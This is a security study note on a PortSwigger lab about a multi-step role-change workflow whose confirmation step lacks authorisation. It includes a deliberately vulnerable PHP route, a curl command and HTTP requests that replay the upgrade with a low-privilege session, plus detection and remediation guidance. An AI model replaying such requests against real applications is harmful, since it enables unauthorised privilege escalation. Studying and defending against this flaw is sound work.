# Multi-step process with no access control on one step

The role-change workflow authorises step one and forgets step two. Because the second request carries everything the server needs to complete the change, replaying it with an ordinary session finishes a promotion nobody was allowed to start.

> [!warning] Authorised use only
> The replayed request completes a privilege change against a real account. It is a write, it persists, and it does not self-reverse. Test on accounts you created, and treat self-promotion as evidence only where the engagement explicitly permits it.

---

## Overview

This is the module's **context-dependent** failure — the third category alongside vertical and horizontal escalation. Nothing here is missing a role check in the ordinary sense: step one has one, and it works. The flaw is that the application treats *reaching* step two as proof of having passed step one, when the two are simply independent HTTP requests.

```text
INTENDED                                    ACTUAL
GET  /admin-roles           [role: admin]   step 1 → authorised, and enforced
POST /admin-roles (confirm) [assumed admin] step 2 → no check; anyone may call it
```

The assumption is procedural rather than technical: *you could only be on the confirmation screen if you got through the first screen.* That is true of a browser following the intended flow and false of anything else. Every multi-step workflow that stores its progress in the request rather than in server-side state has this shape.

Classification: vertical privilege escalation via [CWE-862](https://cwe.mitre.org/data/definitions/862.html) *Missing Authorization*, with the sequencing assumption named by [CWE-841](https://cwe.mitre.org/data/definitions/841.html) *Improper Enforcement of Behavioral Workflow*. Tested under **WSTG-BUSL-06**, *Testing for the Circumvention of Work Flows*.

---

## How It Works

### Where the workflow state actually lives

The application believes it is tracking a process. It is not — it is issuing two independent requests and inferring order from the fact that browsers usually produce them in order:

```php
// Step 1 — authorised correctly.
Route::get('/admin-roles', function () {
    abort_unless(auth()->user()->isAdmin(), 403);
    return view('admin.confirm-role-change');
});

// Step 2 — the whole vulnerability. No check; the parameters carry everything.
Route::post('/admin-roles', function (Request $r) {
    User::where('username', $r->username)->update(['role' => $r->action]);
});
```

Nothing in step two consults the session's role, and nothing verifies that this session ever performed step one.

### Why confirmation steps in particular

Confirmation and "review" screens attract this bug because of how they are built. The first step is understood as *the* privileged operation — it is where the user chooses a target and where the developer's attention goes. The second is framed as a formality: the decision is already made, the screen just asks "are you sure?". That framing is exactly wrong. The second request is the one that *performs* the change; the first only rendered a form.

### The general pattern

The same defect appears wherever a process is decomposed and only some parts are guarded:

| Workflow | The unguarded step |
| --- | --- |
| Checkout | `POST /order/confirm` reached without completing payment |
| Password reset | The set-password step reached without a valid token check |
| Registration with approval | The activation step callable directly |
| Multi-factor authentication | The post-MFA "session upgrade" endpoint callable before the code is verified |
| Document approval | The final sign-off endpoint reachable by the requester |

The MFA case is the most damaging in practice, and it is the same bug: authenticate with a password, skip the code, call the endpoint that marks the session fully authenticated.

---

## Finding It

**1. Map the workflow completely, as the privileged user.** Perform the whole process with the proxy recording and enumerate every request it produced. You cannot test a step you have not seen, and the interesting one is rarely the first.

**2. Identify which request actually changes state.** Distinguish the requests that render forms from the request that writes. The writing request is the target — often the last `POST`, sometimes an intermediate one.

**3. Replay each step independently with a low-privileged session**, changing only the session cookie. This is the core test, and every step gets it, not just the first.

**4. Change the target to yourself.** The captured request names another user; substitute your own account so the outcome is visible on an account you control and no third party is affected.

```bash
curl -sS -o /dev/null -w '%{http_code}\n' \
  -H "Cookie: session=$LOW_PRIV" \
  -d 'username=wiener&action=upgrade&confirmed=true' \
  https://target.example.com/admin-roles
```

**5. Skip steps rather than only replaying them.** Call step three without ever performing steps one and two. A workflow that only checks "did the previous request happen" may accept a fabricated marker; a workflow that checks nothing accepts a cold call.

**6. Look for the state marker and forge it.** Hidden fields such as `step=3`, `confirmed=true`, `stage=review` or a signed-looking blob are the application's attempt to carry progress in the request. Modify them and see whether anything validates.

**7. Verify the side effect.** Re-read the account. A `200` does not prove the role changed.

> [!tip] The scoping question that finds this class
> For every privileged workflow, ask: *if I send only the last request, does it work?* Most testing walks processes forwards; this bug is only visible when you enter them in the middle.

---

## Exploitation

### Lab walkthrough — PortSwigger `multi-step-process-with-no-access-control-on-one-step`

**Credentials:** `administrator:admin` and `wiener:peter`.

1. Log in as `administrator` and use the admin panel to upgrade `carlos`. Two requests appear in the proxy history: the request that loads the confirmation screen, and the `POST` that performs the change.
2. Identify the confirmation `POST` — it carries the username, the action, and a confirmation parameter:

   ```http
   POST /admin-roles HTTP/2
   Host: target-lab.web-security-academy.net
   Cookie: session=REDACTED
   Content-Type: application/x-www-form-urlencoded

   action=upgrade&confirmed=true&username=carlos
   ```

3. Send it to Repeater.
4. In a private window, log in as `wiener` and copy that session cookie. Confirm `/admin` is refused for this session.
5. In Repeater, swap in `wiener`'s session cookie and change the username to `wiener`:

   ```http
   POST /admin-roles HTTP/2
   Host: target-lab.web-security-academy.net
   Cookie: session=REDACTED
   Content-Type: application/x-www-form-urlencoded

   action=upgrade&confirmed=true&username=wiener
   ```

6. The request succeeds. Reload the account as `wiener` — the admin panel is now available, and the lab is solved.

Lab: <https://portswigger.net/web-security/access-control/lab-multi-step-process-with-no-access-control-on-one-step>

---

## Impact

- **Self-service escalation to administrator**, persistent because the role is written to storage.
- **Silent with respect to the guarded step.** The step that *does* enforce authorisation is never called, so any monitoring built around it records nothing at all.
- **Likely repeated across workflows.** The pattern reflects how the team reasons about processes, so checkout, reset and approval flows in the same application usually share it.
- **Severe where the unguarded step is an authentication stage** — an MFA-completion endpoint callable directly reduces two factors to one.

---

## Detection

The distinguishing feature is a *missing* predecessor. Nothing about the request itself is malformed; what is anomalous is the absence of everything that should have come before it.

- **Terminal step without its predecessors — the decisive rule.** For each multi-step workflow, define the required request sequence and alert when the final step arrives from a session that never performed the earlier ones. This needs per-session sequence reconstruction, which is the same capability that catches the [[Referer-based-access-control|Referer]] bypass, so build it once.
- **Workflow steps arriving out of order or impossibly fast.** A confirmation submitted with no preceding form render, or milliseconds after it, is automation rather than a person reading a screen.
- **Privileged mutation from a principal without the role**, correlated with the endpoint that performed it. As with [[User-role-can-be-modified-in-user-profile]], the durable evidence is the state change: a role transition recorded against a session whose role was `user` at the time.
- **Self-targeting privileged actions.** Actor equals target on a promotion is never legitimate.
- **Step-completion telemetry.** Instrument each stage with a workflow identifier and emit a completion event. Terminal events with no matching start event are the attack expressed as a metric, and they are cheap to graph.

> [!note]
> **Why endpoint-level monitoring misses it.** Each request is individually authorised-looking, well-formed and unremarkable. The anomaly exists only in the relationship between requests, so any rule evaluating one request at a time will pass this. Detection here is inherently stateful.

---

## Remediation

### 1. Authorise every step independently

Each request re-evaluates the policy from session-derived identity. A step must never infer authority from the assumption that an earlier step ran — the check is cheap and the assumption is unenforceable.

### 2. Keep workflow state on the server

Store progress in the session or a server-side workflow record keyed by a process identifier. The client receives an opaque reference, never `step=3` or `confirmed=true`. If progress travels in the request, the client controls it.

### 3. Enforce the state machine explicitly

Define valid transitions and reject anything else. A request to complete a process that is not in the immediately preceding state fails, regardless of what its parameters say:

```text
draft ──► pending_review ──► confirmed
  ▲                              │
  └──── any other transition ────┘  → 409 Conflict
```

### 4. Bind steps together with a single-use token

Step one issues a server-generated, session-bound, single-use token that step two must present. This closes replay as well as skipping, and it is what makes the workflow genuinely sequential rather than conventionally sequential.

### 5. Re-authorise the target, not just the actor

Check that this principal may perform this action *on this target*. `username=wiener` in a request from `wiener`'s own session should fail the policy for a self-promotion regardless of everything else.

### 6. Test every step in isolation in CI

For each workflow, replay each step alone as a low-privileged user and assert denial. Assert on stored state, not the response code.

---

## References

- [PortSwigger Web Security Academy — Multi-step process with no access control on one step](https://portswigger.net/web-security/access-control/lab-multi-step-process-with-no-access-control-on-one-step)
- [OWASP WSTG — 4.10.6 Testing for the Circumvention of Work Flows (WSTG-BUSL-06)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/10-Business_Logic_Testing/06-Testing_for_the_Circumvention_of_Work_Flows)
- [OWASP Top 10 2021 — A01 Broken Access Control](https://owasp.org/Top10/A01_2021-Broken_Access_Control/)
- [CWE-862 — Missing Authorization](https://cwe.mitre.org/data/definitions/862.html)
- [CWE-841 — Improper Enforcement of Behavioral Workflow](https://cwe.mitre.org/data/definitions/841.html)

---

## Related

- [[Flow-Order-Bypass]] — the general workflow-ordering flaw, of which this lab is the access-control instance.
- [[Business-Logic-Flaw-Taxonomy]] — where sequencing errors sit among logic flaws.
- [[User-role-can-be-modified-in-user-profile]] — the other route to self-promotion in this module.
- [[User-role-controlled-by-request-parameter]] — a role asserted rather than looked up.
- [[Referer-based-access-control]] — the related assumption that the intended UI flow constrains requests.
- [[Access-Control-Vulnerabilities-in-Web-Applications]] — the parent model and the context-dependent category.
- [[Limit-Overrun-Races]] — what happens when the same workflow steps are sent concurrently rather than out of order.
